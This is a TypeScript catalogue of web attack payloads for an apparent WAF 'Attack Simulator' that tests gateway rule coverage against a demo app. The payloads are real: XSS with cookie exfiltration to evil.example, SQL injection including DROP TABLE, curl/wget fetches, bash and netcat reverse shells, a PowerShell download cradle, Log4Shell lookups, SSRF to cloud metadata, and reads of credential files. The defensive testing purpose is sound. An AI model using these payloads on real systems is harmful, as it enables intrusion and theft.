// The attack catalog behind the Attack Simulator page.
//
// Every entry is a real, published payload shape for the class it names - the same strings a
// scanner or a human attacker sends - and every one is fired as a real HTTP request through the
// gateway at gateway/defense/server.js to the protected demo app behind it. Nothing here is
// evaluated, and no payload is tuned to pass a rule: if the gateway's current rule set does not
// catch it, the console shows it as NOT CAUGHT and the miss is listed as a coverage gap.
//
// Placeholders in `path` and `body`:
//   {p} raw payload            {u} URL-encoded payload            {j} JSON-escaped payload
//
// `browserCannotSend` marks payloads that need a raw HTTP client. A browser refuses to set
// User-Agent and cannot send a bare header line, so the console reports those as skipped
// instead of pretending they ran.

export type AttackCategoryId =
  | 'xss'
  | 'sqli'
  | 'traversal'
  | 'cmdi'
  | 'ssrf'
  | 'xxe'
  | 'ssti'
  | 'nosqli'
  | 'log4shell'
  | 'prototype'
  | 'deser'
  | 'redirect'
  | 'crlf'
  | 'admin'
  | 'encoded'
  | 'ldap'
  | 'scanner'
  | 'sensitive'
  | 'creds';

export interface AttackCategory {
  id: AttackCategoryId;
  label: string;
  owasp: string;
  what: string;
}

export const ATTACK_CATEGORIES: AttackCategory[] = [
  { id: 'xss', label: 'Cross-site scripting', owasp: 'A03 Injection', what: 'Script that would run in another user\'s browser if the page reflected it unescaped.' },
  { id: 'sqli', label: 'SQL injection', owasp: 'A03 Injection', what: 'SQL that would be concatenated into a query instead of bound as data.' },
  { id: 'traversal', label: 'Path traversal / LFI', owasp: 'A01 Broken Access Control', what: 'A path that walks out of the web root to read a file on the server.' },
  { id: 'cmdi', label: 'Command injection', owasp: 'A03 Injection', what: 'Shell metacharacters that would chain a second command onto a system call.' },
  { id: 'ssrf', label: 'Server-side request forgery', owasp: 'A10 SSRF', what: 'A URL that makes the server call an internal address or a cloud metadata endpoint.' },
  { id: 'xxe', label: 'XML external entity', owasp: 'A05 Security Misconfiguration', what: 'An XML document whose entity pulls a local file or an internal URL into the reply.' },
  { id: 'ssti', label: 'Template injection', owasp: 'A03 Injection', what: 'Template syntax that a server-side renderer would evaluate instead of printing.' },
  { id: 'nosqli', label: 'NoSQL injection', owasp: 'A03 Injection', what: 'A query operator that turns a login filter into "match anything".' },
  { id: 'log4shell', label: 'Log4Shell / JNDI', owasp: 'A06 Vulnerable Components', what: 'A lookup string a vulnerable logger would resolve to a remote payload.' },
  { id: 'prototype', label: 'Prototype pollution', owasp: 'A08 Integrity Failures', what: 'A key that would walk onto Object.prototype and change every object after it.' },
  { id: 'deser', label: 'Insecure deserialization', owasp: 'A08 Integrity Failures', what: 'A serialized object that a trusting unserialize would rebuild into code paths.' },
  { id: 'redirect', label: 'Open redirect', owasp: 'A01 Broken Access Control', what: 'A link that would bounce a user from your domain to an attacker\'s.' },
  { id: 'crlf', label: 'Header / CRLF injection', owasp: 'A03 Injection', what: 'Carriage-return and newline characters that would split the response headers.' },
  { id: 'admin', label: 'Admin surface probing', owasp: 'A05 Security Misconfiguration', what: 'Requests for the panels, keys and config files that should never be exposed.' },
  { id: 'encoded', label: 'Encoding evasion', owasp: 'A03 Injection', what: 'The same attacks with encoding layers, the way a filter bypass looks in the wild.' },
  { id: 'ldap', label: 'LDAP injection', owasp: 'A03 Injection', what: 'Filter syntax that would make an LDAP search match every entry.' },
  { id: 'scanner', label: 'Scanner fingerprint', owasp: 'A05 Security Misconfiguration', what: 'A request from a known scanning tool, identified by its User-Agent.' },
  { id: 'sensitive', label: 'Sensitive data in a request', owasp: 'A02 Cryptographic Failures', what: 'A card number sent in the clear, which a DLP rule should refuse.' },
  { id: 'creds', label: 'Default credentials', owasp: 'A07 Authentication Failures', what: 'The admin/admin pairs that are still tried first on every exposed login.' },
];

export interface AttackRequest {
  method: 'GET' | 'POST';
  path: string;
  body?: string;
  contentType?: string;
  headers?: Record<string, string>;
}

export interface AttackPayload {
  id: string;
  cat: AttackCategoryId;
  name: string;
  payload: string;
  request: AttackRequest;
  note?: string;
  browserCannotSend?: boolean;
}

const GET_Q = (p: string): AttackRequest => ({ method: 'GET', path: `/search?q=${p}` });
const GET_ID = (p: string): AttackRequest => ({ method: 'GET', path: `/items?id=${p}` });
const GET_RAW = (p: string): AttackRequest => ({ method: 'GET', path: p });
// text/plain, not application/json: a browser sends a simple content type with no CORS
// preflight, and the gateway answers a preflight from the protected app, which does not
// carry the CORS headers. The gateway inspects the raw body either way, so the payload the
// rule engine sees is identical.
const POST_LOGIN = (body: string): AttackRequest => ({ method: 'POST', path: '/login', body, contentType: 'text/plain;charset=UTF-8' });
const POST_FORM = (body: string): AttackRequest => ({ method: 'POST', path: '/login', body, contentType: 'application/x-www-form-urlencoded' });

export const ATTACKS: AttackPayload[] = [
  // ------------------------------------------------------------------ cross-site scripting
  { id: 'xss-01', cat: 'xss', name: 'Script tag in a search field', payload: '<script>alert(document.cookie)</script>', request: GET_Q('{u}'), note: 'The oldest XSS payload there is. If the results page prints q unescaped, the cookie leaves.' },
  { id: 'xss-02', cat: 'xss', name: 'Image error handler', payload: '<img src=x onerror=alert(1)>', request: GET_Q('{u}'), note: 'No script tag at all, so a filter that only looks for <script> misses it.' },
  { id: 'xss-03', cat: 'xss', name: 'Attribute break-out with SVG', payload: '"><svg/onload=alert(1)>', request: GET_Q('{u}'), note: 'Closes an attribute value first, then loads the handler.' },
  { id: 'xss-04', cat: 'xss', name: 'Iframe with a javascript: URL', payload: '<iframe src="javascript:alert(1)"></iframe>', request: GET_Q('{u}') },
  { id: 'xss-05', cat: 'xss', name: 'javascript: link', payload: 'javascript:alert(document.domain)', request: GET_ID('{u}') },
  { id: 'xss-06', cat: 'xss', name: 'Body onload', payload: '<body onload=alert(1)>', request: GET_Q('{u}') },
  { id: 'xss-07', cat: 'xss', name: 'Details ontoggle', payload: '<details open ontoggle=alert(1)>', request: GET_Q('{u}'), note: 'Fires without any user interaction once the element opens.' },
  { id: 'xss-08', cat: 'xss', name: 'Cookie exfiltration', payload: '\'><img src=x onerror=fetch(\'https://evil.example/c?d=\'+document.cookie)>', request: GET_Q('{u}'), note: 'This is the payload shape that actually steals a session, not just an alert box.' },
  { id: 'xss-09', cat: 'xss', name: 'Mutation XSS (math/mglyph)', payload: '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>', request: GET_Q('{u}'), note: 'The parser rewrites this into a working handler after sanitising.' },
  { id: 'xss-10', cat: 'xss', name: 'Script tag in a login field', payload: '<script>alert(1)</script>', request: POST_LOGIN('{"username":"{j}","password":"x"}') },

  // ------------------------------------------------------------------ SQL injection
  { id: 'sqli-01', cat: 'sqli', name: 'Tautology in an id', payload: "' OR '1'='1' --", request: GET_ID('{u}'), note: 'Turns WHERE id = … into WHERE true, which returns every row.' },
  { id: 'sqli-02', cat: 'sqli', name: 'UNION SELECT over the users table', payload: '1 UNION SELECT username, password FROM users--', request: GET_ID('{u}') },
  { id: 'sqli-03', cat: 'sqli', name: 'Stacked DROP TABLE', payload: '1; DROP TABLE items--', request: GET_ID('{u}'), note: 'Only lands where the driver allows stacked statements, and then it is the whole table.' },
  { id: 'sqli-04', cat: 'sqli', name: 'MySQL comment terminator', payload: "' OR 1=1#", request: GET_ID('{u}') },
  { id: 'sqli-05', cat: 'sqli', name: 'Time-based blind (SLEEP)', payload: "1' AND SLEEP(5)--", request: GET_ID('{u}'), note: 'No output needed: the five-second pause answers the question.' },
  { id: 'sqli-06', cat: 'sqli', name: 'Quoted tautology', payload: "' AND '1'='1", request: GET_ID('{u}') },
  { id: 'sqli-07', cat: 'sqli', name: 'Authentication bypass', payload: "admin'--", request: POST_LOGIN('{"username":"{j}","password":"x"}'), note: 'Comments out the password check when the query is built by hand.' },
  { id: 'sqli-08', cat: 'sqli', name: 'UNION ALL with NULL padding', payload: '1 UNION ALL SELECT NULL,NULL,NULL--', request: GET_ID('{u}'), note: 'The padding probe that finds the column count before the real read.' },
  { id: 'sqli-09', cat: 'sqli', name: 'Error-based extraction', payload: "1' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--", request: GET_ID('{u}') },
  { id: 'sqli-10', cat: 'sqli', name: 'Tautology with a block comment', payload: "' OR '1'='1' /*", request: GET_ID('{u}') },

  // ------------------------------------------------------------------ path traversal
  { id: 'trav-01', cat: 'traversal', name: 'Classic ../../etc/passwd', payload: '../../../etc/passwd', request: GET_RAW('/download?file={u}') },
  { id: 'trav-02', cat: 'traversal', name: 'URL-encoded traversal', payload: '..%2f..%2f..%2fetc%2fpasswd', request: GET_RAW('/download?file={p}'), note: 'Sent already-encoded, so a filter that runs before decoding sees nothing.' },
  { id: 'trav-03', cat: 'traversal', name: 'Doubled-dot filter bypass', payload: '....//....//etc/passwd', request: GET_RAW('/download?file={u}') },
  { id: 'trav-04', cat: 'traversal', name: 'Backslash traversal (Windows)', payload: '..\\..\\windows\\win.ini', request: GET_RAW('/download?file={u}') },
  { id: 'trav-05', cat: 'traversal', name: 'Proc environment read', payload: '/proc/self/environ', request: GET_RAW('/download?file={u}') },
  { id: 'trav-06', cat: 'traversal', name: 'Null-byte extension trick', payload: '/etc/passwd%00.png', request: GET_RAW('/download?file={p}') },
  { id: 'trav-07', cat: 'traversal', name: 'Windows SAM hive', payload: '....\\....\\windows\\system32\\config\\sam', request: GET_RAW('/download?file={u}') },
  { id: 'trav-08', cat: 'traversal', name: 'Dotfile from the web root', payload: '/var/www/.env', request: GET_RAW('/download?file={u}') },

  // ------------------------------------------------------------------ command injection
  { id: 'cmdi-01', cat: 'cmdi', name: 'Semicolon cat passwd', payload: '; cat /etc/passwd', request: GET_Q('{u}') },
  { id: 'cmdi-02', cat: 'cmdi', name: 'Pipe to whoami', payload: '| whoami', request: GET_Q('{u}') },
  { id: 'cmdi-03', cat: 'cmdi', name: 'Backtick substitution', payload: '`id`', request: GET_Q('{u}') },
  { id: 'cmdi-04', cat: 'cmdi', name: '$() download and run', payload: '$(curl -s https://evil.example/x.sh)', request: GET_Q('{u}') },
  { id: 'cmdi-05', cat: 'cmdi', name: 'AND-chained wget', payload: '&& wget https://evil.example/shell.sh', request: GET_Q('{u}') },
  { id: 'cmdi-06', cat: 'cmdi', name: 'Reverse shell with bash', payload: ';bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', request: GET_Q('{u}') },
  { id: 'cmdi-07', cat: 'cmdi', name: 'Netcat reverse shell', payload: '| nc -e /bin/sh 10.0.0.1 4444', request: GET_Q('{u}') },
  { id: 'cmdi-08', cat: 'cmdi', name: 'PowerShell download cradle', payload: ';powershell -c "IEX(New-Object Net.WebClient).DownloadString(\'https://evil.example/a.ps1\')"', request: GET_Q('{u}') },

  // ------------------------------------------------------------------ SSRF
  { id: 'ssrf-01', cat: 'ssrf', name: 'Loopback control endpoint', payload: 'http://127.0.0.1:8600/__sentinel/status', request: GET_Q('{u}'), note: 'The gateway\'s own control API is exactly what an SSRF wants: reachable only from inside.' },
  { id: 'ssrf-02', cat: 'ssrf', name: 'AWS metadata credentials', payload: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', request: GET_Q('{u}') },
  { id: 'ssrf-03', cat: 'ssrf', name: 'Localhost service', payload: 'http://localhost:8700/', request: GET_Q('{u}') },
  { id: 'ssrf-04', cat: 'ssrf', name: 'GCP metadata server', payload: 'http://metadata.google.internal/computeMetadata/v1/', request: GET_Q('{u}') },
  { id: 'ssrf-05', cat: 'ssrf', name: 'file:// scheme', payload: 'file:///etc/passwd', request: GET_Q('{u}') },
  { id: 'ssrf-06', cat: 'ssrf', name: 'gopher to Redis', payload: 'gopher://127.0.0.1:6379/_INFO', request: GET_Q('{u}') },
  { id: 'ssrf-07', cat: 'ssrf', name: 'Private LAN router', payload: 'http://192.168.1.1/admin', request: GET_Q('{u}') },
  { id: 'ssrf-08', cat: 'ssrf', name: 'Internal actuator', payload: 'http://172.16.0.5:8080/actuator/env', request: GET_Q('{u}') },

  // ------------------------------------------------------------------ XXE
  { id: 'xxe-01', cat: 'xxe', name: 'Entity reads /etc/passwd', payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', request: { method: 'POST', path: '/import', body: '{p}', contentType: 'text/plain;charset=UTF-8' } },
  { id: 'xxe-02', cat: 'xxe', name: 'Parameter entity', payload: '<!DOCTYPE data [<!ENTITY % file SYSTEM "file:///etc/passwd">]>', request: { method: 'POST', path: '/import', body: '{p}', contentType: 'text/plain;charset=UTF-8' } },
  { id: 'xxe-03', cat: 'xxe', name: 'Entity to metadata endpoint', payload: '<!DOCTYPE r [<!ENTITY e SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&e;</r>', request: { method: 'POST', path: '/import', body: '{p}', contentType: 'text/plain;charset=UTF-8' } },
  { id: 'xxe-04', cat: 'xxe', name: 'Billion laughs', payload: '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol1 "&lol;&lol;&lol;">]><lolz>&lol1;</lolz>', request: { method: 'POST', path: '/import', body: '{p}', contentType: 'text/plain;charset=UTF-8' }, note: 'No SYSTEM keyword, so it is an entity-expansion bomb rather than a file read.' },

  // ------------------------------------------------------------------ template injection
  { id: 'ssti-01', cat: 'ssti', name: 'Jinja arithmetic probe', payload: '{{7*7}}', request: GET_Q('{u}'), note: 'Prints 49 instead of {{7*7}} if the server renders it.' },
  { id: 'ssti-02', cat: 'ssti', name: 'Twig string multiplication', payload: "{{7*'7'}}", request: GET_Q('{u}') },
  { id: 'ssti-03', cat: 'ssti', name: 'ERB expression', payload: '<%= 7*7 %>', request: GET_Q('{u}') },
  { id: 'ssti-04', cat: 'ssti', name: 'Python globals to command execution', payload: "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", request: GET_Q('{u}') },
  { id: 'ssti-05', cat: 'ssti', name: 'Expression-language probe', payload: '${7*7}', request: GET_Q('{u}'), note: 'Spring EL and JSP use ${…} where Jinja uses {{…}}.' },

  // ------------------------------------------------------------------ NoSQL injection
  { id: 'nosql-01', cat: 'nosqli', name: '$ne login bypass', payload: '{"$ne":null}', request: POST_LOGIN('{"username":{"$ne":null},"password":{"$ne":null}}'), note: 'Matches any user whose name is not null, so the password check never matters.' },
  { id: 'nosql-02', cat: 'nosqli', name: '$gt empty string', payload: '{"$gt":""}', request: POST_LOGIN('{"username":{"$gt":""},"password":{"$gt":""}}') },
  { id: 'nosql-03', cat: 'nosqli', name: 'Bracket-syntax operator', payload: '[$ne]=x', request: POST_FORM('username{p}=x&password{p}=x'), note: 'The same operator through form encoding, which some parsers expand into an object.' },
  { id: 'nosql-04', cat: 'nosqli', name: '$where server-side sleep', payload: '{"$where":"sleep(5000)"}', request: POST_LOGIN('{"username":{"$where":"sleep(5000)"},"password":"x"}') },
  { id: 'nosql-05', cat: 'nosqli', name: '$regex prefix hunt', payload: '{"$regex":"^a"}', request: POST_LOGIN('{"username":{"$regex":"^a"},"password":{"$ne":null}}') },

  // ------------------------------------------------------------------ Log4Shell / JNDI
  { id: 'log4j-01', cat: 'log4shell', name: 'JNDI LDAP lookup', payload: '${jndi:ldap://evil.example/a}', request: GET_Q('{u}'), note: 'One logged string was enough to own a JVM in December 2021.' },
  { id: 'log4j-02', cat: 'log4shell', name: 'Lower-case obfuscation', payload: '${${lower:j}ndi:ldap://evil.example/Exploit}', request: GET_Q('{u}'), note: 'The lookup word is built at runtime so a plain text match misses it.' },
  { id: 'log4j-03', cat: 'log4shell', name: 'JNDI RMI lookup', payload: '${jndi:rmi://10.0.0.1:1099/obj}', request: GET_Q('{u}') },
  { id: 'log4j-04', cat: 'log4shell', name: 'JNDI DNS exfiltration', payload: '${jndi:dns://evil.example/x}', request: GET_Q('{u}') },

  // ------------------------------------------------------------------ prototype pollution
  { id: 'proto-01', cat: 'prototype', name: '__proto__ bracket key', payload: '__proto__[polluted]=1', request: GET_RAW('/search?{p}') },
  { id: 'proto-02', cat: 'prototype', name: 'constructor.prototype key', payload: 'constructor[prototype][polluted]=1', request: GET_RAW('/search?{p}') },
  { id: 'proto-03', cat: 'prototype', name: '__proto__ in a JSON body', payload: '{"__proto__":{"isAdmin":true}}', request: POST_LOGIN('{p}') },
  { id: 'proto-04', cat: 'prototype', name: 'Dotted prototype key', payload: '__proto__.isAdmin=true', request: GET_RAW('/search?{p}') },

  // ------------------------------------------------------------------ deserialization
  { id: 'deser-01', cat: 'deser', name: 'Java serialized HashMap', payload: 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==', request: POST_LOGIN('{"session":"{j}"}'), note: 'rO0AB is the base64 header of every Java serialized stream.' },
  { id: 'deser-02', cat: 'deser', name: 'PHP object with a gadget', payload: 'O:8:"stdClass":1:{s:4:"exec";s:2:"id";}', request: POST_LOGIN('{"session":"{j}"}') },
  { id: 'deser-03', cat: 'deser', name: 'Java stream, hex form', payload: 'aced0005737200116a6176612e7574696c2e486173684d6170', request: POST_LOGIN('{"session":"{j}"}') },
  { id: 'deser-04', cat: 'deser', name: 'Python pickle', payload: "pickle.loads(b'cos\\nsystem\\n(S\"id\"\\ntR.')", request: POST_LOGIN('{"session":"{j}"}') },

  // ------------------------------------------------------------------ open redirect
  { id: 'redir-01', cat: 'redirect', name: 'Absolute URL in a redirect parameter', payload: 'https://evil.example/login', request: GET_RAW('/redirect?url={u}') },
  { id: 'redir-02', cat: 'redirect', name: 'Protocol-relative target', payload: '//evil.example/phish', request: GET_RAW('/redirect?url={u}') },
  { id: 'redir-03', cat: 'redirect', name: 'Encoded next parameter', payload: 'https:%2F%2Fevil.example', request: GET_RAW('/go?next={p}') },
  { id: 'redir-04', cat: 'redirect', name: 'Backslash trick', payload: '/\\evil.example', request: GET_RAW('/login?next={u}') },

  // ------------------------------------------------------------------ header / CRLF injection
  { id: 'crlf-01', cat: 'crlf', name: 'Injected Set-Cookie', payload: '%0d%0aSet-Cookie:session=attacker', request: GET_Q('{p}'), note: 'If the app echoes q into a header, this line becomes a second header.' },
  { id: 'crlf-02', cat: 'crlf', name: 'Injected Location header', payload: 'x%0d%0aLocation:https://evil.example', request: GET_Q('{p}') },
  { id: 'crlf-03', cat: 'crlf', name: 'Header smuggling with LF only', payload: '%0aX-Injected:1', request: GET_Q('{p}') },
  { id: 'crlf-04', cat: 'crlf', name: 'Response split into a body', payload: 'x%0d%0a%0d%0a<html>injected</html>', request: GET_Q('{p}') },

  // ------------------------------------------------------------------ admin surface probing
  { id: 'admin-01', cat: 'admin', name: 'Spring actuator env', payload: '/actuator/env', request: GET_RAW('{p}') },
  { id: 'admin-02', cat: 'admin', name: 'Spring actuator heapdump', payload: '/actuator/heapdump', request: GET_RAW('{p}') },
  { id: 'admin-03', cat: 'admin', name: 'AWS credentials file', payload: '/.aws/credentials', request: GET_RAW('{p}') },
  { id: 'admin-04', cat: 'admin', name: 'SSH private key', payload: '/.ssh/id_rsa', request: GET_RAW('{p}') },
  { id: 'admin-05', cat: 'admin', name: 'phpMyAdmin panel', payload: '/phpmyadmin/index.php', request: GET_RAW('{p}') },
  { id: 'admin-06', cat: 'admin', name: 'macOS metadata file', payload: '/.DS_Store', request: GET_RAW('{p}') },
  { id: 'admin-07', cat: 'admin', name: 'Apache server-status', payload: '/server-status', request: GET_RAW('{p}') },
  { id: 'admin-08', cat: 'admin', name: 'Exposed git config', payload: '/.git/config', request: GET_RAW('{p}') },

  // ------------------------------------------------------------------ encoding evasion
  { id: 'enc-01', cat: 'encoded', name: 'Double-encoded script tag', payload: '%253Cscript%253Ealert(1)%253C%252Fscript%253E', request: GET_Q('{p}'), note: 'Encoded twice, so a filter that decodes once still sees an encoded string.' },
  { id: 'enc-02', cat: 'encoded', name: 'Fully encoded image handler', payload: '%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E', request: GET_Q('{p}') },
  { id: 'enc-03', cat: 'encoded', name: 'Double-encoded tautology', payload: '%2527%2520OR%25201%253D1--', request: GET_ID('{p}') },
  { id: 'enc-04', cat: 'encoded', name: 'Encoded dot-dot-slash', payload: '%2e%2e%2f%2e%2e%2fetc%2fpasswd', request: GET_RAW('/download?file={p}') },
  { id: 'enc-05', cat: 'encoded', name: 'Overlong UTF-8 traversal', payload: '%c0%ae%c0%ae%c0%afetc%c0%afpasswd', request: GET_RAW('/download?file={p}'), note: 'A 2005-era bypass: two-byte encodings of "." that some decoders still accept.' },

  // ------------------------------------------------------------------ LDAP injection
  { id: 'ldap-01', cat: 'ldap', name: 'Filter break-out', payload: '*)(uid=*))(|(uid=*', request: GET_Q('{u}') },
  { id: 'ldap-02', cat: 'ldap', name: 'Wildcard password match', payload: 'admin)(&(password=*))', request: GET_Q('{u}') },
  { id: 'ldap-03', cat: 'ldap', name: 'Object-class wildcard', payload: '*)(objectClass=*', request: GET_Q('{u}') },

  // ------------------------------------------------------------------ scanner fingerprint
  { id: 'scan-01', cat: 'scanner', name: 'sqlmap User-Agent', payload: 'sqlmap/1.7.2#stable (https://sqlmap.org)', request: { method: 'GET', path: '/search?q=test', headers: { 'user-agent': '{p}' } }, browserCannotSend: true, note: 'Blocked by the scanner rule, but a browser will not let a page set User-Agent.' },
  { id: 'scan-02', cat: 'scanner', name: 'Nikto User-Agent', payload: 'Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:000331)', request: { method: 'GET', path: '/', headers: { 'user-agent': '{p}' } }, browserCannotSend: true },

  // ------------------------------------------------------------------ sensitive data
  { id: 'sens-01', cat: 'sensitive', name: 'Visa card number in a query', payload: '4111111111111111', request: GET_Q('{p}'), note: 'The classic test number, valid Luhn, so a DLP rule has something real to match.' },
  { id: 'sens-02', cat: 'sensitive', name: 'Mastercard number in a query', payload: '5500005555555559', request: GET_Q('{p}') },
  { id: 'sens-03', cat: 'sensitive', name: 'Amex number in a body', payload: '378282246310005', request: POST_LOGIN('{"username":"x","password":"{j}"}') },

  // ------------------------------------------------------------------ default credentials
  { id: 'cred-01', cat: 'creds', name: 'admin / admin', payload: 'admin/admin', request: POST_FORM('username=admin&password=admin') },
  { id: 'cred-02', cat: 'creds', name: 'admin / 123456', payload: 'admin/123456', request: POST_FORM('username=admin&password=123456') },
  { id: 'cred-03', cat: 'creds', name: 'login / password', payload: 'login/password', request: POST_FORM('login=admin&pwd=password') },
];

/** Fill the placeholders in a request template for one payload. */
export function buildRequest(attack: AttackPayload): { path: string; body?: string; contentType?: string; headers?: Record<string, string> } {
  const jsonEscaped = JSON.stringify(attack.payload).slice(1, -1);
  const fill = (s: string) =>
    s
      .split('{u}').join(encodeURIComponent(attack.payload))
      .split('{j}').join(jsonEscaped)
      .split('{p}').join(attack.payload);
  const headers = attack.request.headers
    ? Object.fromEntries(Object.entries(attack.request.headers).map(([k, v]) => [k, fill(v)]))
    : undefined;
  return {
    path: fill(attack.request.path),
    body: attack.request.body === undefined ? undefined : fill(attack.request.body),
    contentType: attack.request.contentType,
    headers,
  };
}

export const CATEGORY_LABEL: Record<AttackCategoryId, string> = ATTACK_CATEGORIES.reduce(
  (acc, c) => ({ ...acc, [c.id]: c.label }),
  {} as Record<AttackCategoryId, string>
);
